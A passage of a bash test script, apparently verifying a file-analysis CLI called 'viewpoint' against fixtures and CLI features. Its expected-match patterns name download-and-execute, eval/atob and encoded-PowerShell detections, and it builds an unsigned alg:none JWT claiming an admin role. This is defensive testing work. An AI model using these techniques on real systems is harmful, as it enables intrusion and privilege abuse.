run_case "media_mkv"     "$FIX/test.mkv"   "MKV|Matroska|EBML"
run_case "media_webm"    "$FIX/test.webm"  "WebM|EBML|Matroska"

run_case "script_sh_clean" "$FIX/clean.sh"       "Shell|sh|text"
run_case "script_sh_susp"  "$FIX/suspicious.sh"  "curl|download|viewpoint_shell_download_pipe_exec"
run_case "script_py_clean" "$FIX/clean.py"       "Python|script|text"
run_case "script_js_susp"  "$FIX/suspicious.js"  "eval|atob|viewpoint_js_eval_atob"
run_case "script_ps_susp"  "$FIX/suspicious.ps1" "PowerShell|EncodedCommand|viewpoint_powershell_encoded_download"

# Crypto / certificates / JWT / SSH keys (Group C)
if command -v openssl >/dev/null 2>&1; then
  openssl req -x509 -newkey rsa:1024 -sha1 -nodes -keyout "$FIX/weak.key" -out "$FIX/weak.pem" -days 365 -subj "/CN=vp-weak-test" >/dev/null 2>&1 || true
  openssl x509 -in "$FIX/weak.pem" -outform DER -out "$FIX/weak.der" >/dev/null 2>&1 || true
  run_case "crypto_x509_pem_weak" "$FIX/weak.pem" "weak signature|RSA.*1024|self-signed"
  run_case "crypto_x509_der_weak" "$FIX/weak.der" "weak signature|RSA.*1024|self-signed"
else
  log_result "NOT_TESTED" "crypto_x509_pem_weak" "openssl not installed"
  log_result "NOT_TESTED" "crypto_x509_der_weak" "openssl not installed"
fi
python3 - "$FIX" <<'PY'
import base64, json, os, sys
fix = sys.argv[1]
def b64u(obj):
    return base64.urlsafe_b64encode(json.dumps(obj, separators=(",", ":")).encode()).rstrip(b"=").decode()
jwt = f"{b64u({'alg': 'none', 'typ': 'JWT'})}.{b64u({'sub': 'alice', 'role': 'admin'})}."
with open(os.path.join(fix, "alg_none.jwt"), "w") as f:
    f.write(jwt + "\n")
PY
run_case "crypto_jwt_alg_none" "$FIX/alg_none.jwt" "alg: none|signature bypass"
if command -v ssh-keygen >/dev/null 2>&1; then
  ssh-keygen -t ed25519 -N "" -C "vp-verify" -f "$FIX/id_ed25519_verify" >/dev/null 2>&1 || true
  SSH_FP="$(ssh-keygen -lf "$FIX/id_ed25519_verify.pub" | awk '{print $2}')"
  SSH_FP_RE="$(python3 -c 'import re, sys; print(re.escape(sys.argv[1]))' "$SSH_FP")"
  run_case "crypto_ssh_pubkey" "$FIX/id_ed25519_verify.pub" "$SSH_FP_RE"
  run_case "crypto_ssh_privkey" "$FIX/id_ed25519_verify" "$SSH_FP_RE"
else
  log_result "NOT_TESTED" "crypto_ssh_pubkey" "ssh-keygen not installed"
  log_result "NOT_TESTED" "crypto_ssh_privkey" "ssh-keygen not installed"
fi

# ---------------------------------------------------------------------------
# 3. CLI features: doctor, --deep, --out <dir>, --out -, compare, stdin, NO_COLOR
# ---------------------------------------------------------------------------
echo | tee -a "$RES/summary.txt"
echo "--- Running CLI & feature checks ---" | tee -a "$RES/summary.txt"

# doctor
if "$BIN" doctor >"$RES/doctor.txt" 2>"$RES/doctor.err"; then
  log_result "PASS" "cli_doctor" "exit=0, bytes=$(wc -c <"$RES/doctor.txt")"
else
  log_result "FAIL" "cli_doctor" "exit=$?"
fi

# --deep
if "$BIN" "$FIX/test.png" --deep --out - >"$RES/deep.json" 2>"$RES/deep.err"; then
  log_result "PASS" "cli_deep" "exit=0, bytes=$(wc -c <"$RES/deep.json")"
else
  log_result "FAIL" "cli_deep" "exit=$?"
fi

# --out <dir> (HTML, Markdown, JSON reports + extracted files)
BUNDLE_DIR="$OUTS/bundle_eml"
if "$BIN" "$FIX/phish.eml" --out "$BUNDLE_DIR" >"$RES/out_dir.txt" 2>"$RES/out_dir.err"; then
  FILES_LIST="$(find "$BUNDLE_DIR" -type f | sort | tr '\n' ' ')"
  if [[ -f "$BUNDLE_DIR/report.json" && -f "$BUNDLE_DIR/report.md" && -f "$BUNDLE_DIR/report.html" ]]; then
    log_result "PASS" "cli_out_dir_reports" "files: $(ls "$BUNDLE_DIR" | tr '\n' ' ')"
  else
    log_result "FAIL" "cli_out_dir_reports" "missing expected report files in: $FILES_LIST"
  fi
else
  log_result "FAIL" "cli_out_dir_reports" "exit=$?"
fi

# --out - JSON validity check
if python3 -c "import json,sys; d=json.load(open(sys.argv[1])); assert 'artifacts' in d and 'findings' in d" "$RES/img_png.json" 2>/dev/null; then
  log_result "PASS" "cli_out_stdout_json" "valid JSON with artifacts+findings"
else
  log_result "FAIL" "cli_out_stdout_json" "invalid JSON structure"
fi

# compare (identical & different)
if "$BIN" "$FIX/test.png" "$FIX/test.png" --out - >"$RES/cmp_same.json" 2>"$RES/cmp_same.err" && \
   python3 -c "import json,sys; assert json.load(open(sys.argv[1]))['identical'] is True" "$RES/cmp_same.json"; then
  log_result "PASS" "cli_compare_same" "identical=true"
else
  log_result "FAIL" "cli_compare_same" "failed compare identical check"
fi

if "$BIN" "$FIX/test.png" "$FIX/test.jpg" --out "$OUTS/cmp_diff" >"$RES/cmp_diff.txt" 2>"$RES/cmp_diff.err" && \
   python3 -c "import json,sys; assert json.load(open(sys.argv[1]))['identical'] is False" "$OUTS/cmp_diff/compare.json" && \
   [[ -f "$OUTS/cmp_diff/compare.md" ]]; then
  log_result "PASS" "cli_compare_diff" "identical=false, compare.json + compare.md created"
else
  log_result "FAIL" "cli_compare_diff" "failed compare diff check"
fi

# stdin (-)
if "$BIN" - --out - <"$FIX/test.png" >"$RES/stdin.json" 2>"$RES/stdin.err" && \
   python3 -c "import json,sys; d=json.load(open(sys.argv[1])); assert 'PNG' in d['artifacts'][0]['identification']['primary']['label']" "$RES/stdin.json"; then
  log_result "PASS" "cli_stdin" "identified PNG from stdin"
else
  log_result "FAIL" "cli_stdin" "failed stdin test"
fi

# NO_COLOR
if NO_COLOR=1 "$BIN" "$FIX/test.png" >"$RES/nocolor.txt" 2>&1 && ! grep -q $'\x1b\[' "$RES/nocolor.txt"; then
  log_result "PASS" "cli_no_color" "no ANSI escape sequences"
else
  log_result "FAIL" "cli_no_color" "ANSI escapes found or non-zero exit"
fi

# Custom YARA rules via XDG_CONFIG_HOME
XDG_TEST="$WORKDIR/xdg_cfg"
mkdir -p "$XDG_TEST/viewpoint/rules"
cat >"$XDG_TEST/viewpoint/rules/custom_verify.yar" <<'EOF'
rule verify_custom_token {
  meta:
    description = "Verification custom rule"
    severity = "medium"
  strings:
    $t = "UNIQUE_VIEWPOINT_RULE_TEST_TOKEN_98765"
  condition:
    $t
}
EOF
if XDG_CONFIG_HOME="$XDG_TEST" "$BIN" "$FIX/yara_custom.txt" --out - >"$RES/custom_yara.json" 2>"$RES/custom_yara.err" && \
   grep -q "verify_custom_token" "$RES/custom_yara.json"; then
  log_result "PASS" "feature_custom_yara" "custom rule verify_custom_token matched"
else
  log_result "FAIL" "feature_custom_yara" "custom rule did not match"
fi

# Broken custom YARA rule must not crash
mkdir -p "$WORKDIR/xdg_bad/viewpoint/rules"
printf 'rule broken { invalid syntax !!!\n' >"$WORKDIR/xdg_bad/viewpoint/rules/broken.yar"
if XDG_CONFIG_HOME="$WORKDIR/xdg_bad" "$BIN" "$FIX/yara_custom.txt" --out - >"$RES/broken_yara.json" 2>"$RES/broken_yara.err"; then
  log_result "PASS" "feature_custom_yara_broken" "broken rule did not crash (exit=0)"
else
  log_result "FAIL" "feature_custom_yara_broken" "broken rule caused exit=$?"
fi

# Encrypted ZIP password prompt (real PTY)
python3 - "$BIN" "$FIX/test_enc.zip" "$RES/password_ok.txt" "$RES/password_bad.txt" <<'PY'
import os, pty, select, subprocess, sys, time

bin_path, zip_path, out_ok, out_bad = sys.argv[1:5]

def run_with_pw(pw):
    master, slave = pty.openpty()
    proc = subprocess.Popen(
        [bin_path, zip_path],
        stdin=slave, stdout=slave, stderr=slave,
        close_fds=True,
        env={**os.environ, "NO_COLOR": "1", "TERM": "xterm-256color"},
    )
    os.close(slave)
    buf = b""
    sent = False
    deadline = time.time() + 10
    while time.time() < deadline:
        r, _, _ = select.select([master], [], [], 0.1)
        if r:
            try:
                chunk = os.read(master, 4096)
                if not chunk:
                    break
                buf += chunk
            except OSError:
                break
        if (not sent) and b"Password" in buf:
            os.write(master, (pw + "\r").encode())
            sent = True
        if proc.poll() is not None and not r:
            break
    try:
        proc.wait(timeout=2)
    except subprocess.TimeoutExpired:
        proc.kill()
    os.close(master)
    return proc.returncode, buf.decode("utf-8", "replace")

rc_ok, txt_ok = run_with_pw("Secret123")
open(out_ok, "w").write(txt_ok)
rc_bad, txt_bad = run_with_pw("WrongPass")
open(out_bad, "w").write(txt_bad)
print(f"PW_OK rc={rc_ok} prompt={'Password' in txt_ok} child={'payload.txt' in txt_ok}")
print(f"PW_BAD rc={rc_bad} prompt={'Password' in txt_bad} err={'could not decrypt' in txt_bad.lower() or 'password' in txt_bad.lower()}")
PY
if grep -q "payload.txt" "$RES/password_ok.txt" && grep -qi "could not decrypt\|wrong\|invalid\|password" "$RES/password_bad.txt"; then
  log_result "PASS" "feature_zip_password" "right pw extracted payload.txt; wrong pw rejected"
else
  log_result "FAIL" "feature_zip_password" "check $RES/password_ok.txt and $RES/password_bad.txt"
fi

echo
echo "=== Summary ==="
echo "PASS=$PASS FAIL=$FAIL NOT_TESTED=$SKIP"
echo "Raw outputs saved in: $RES"
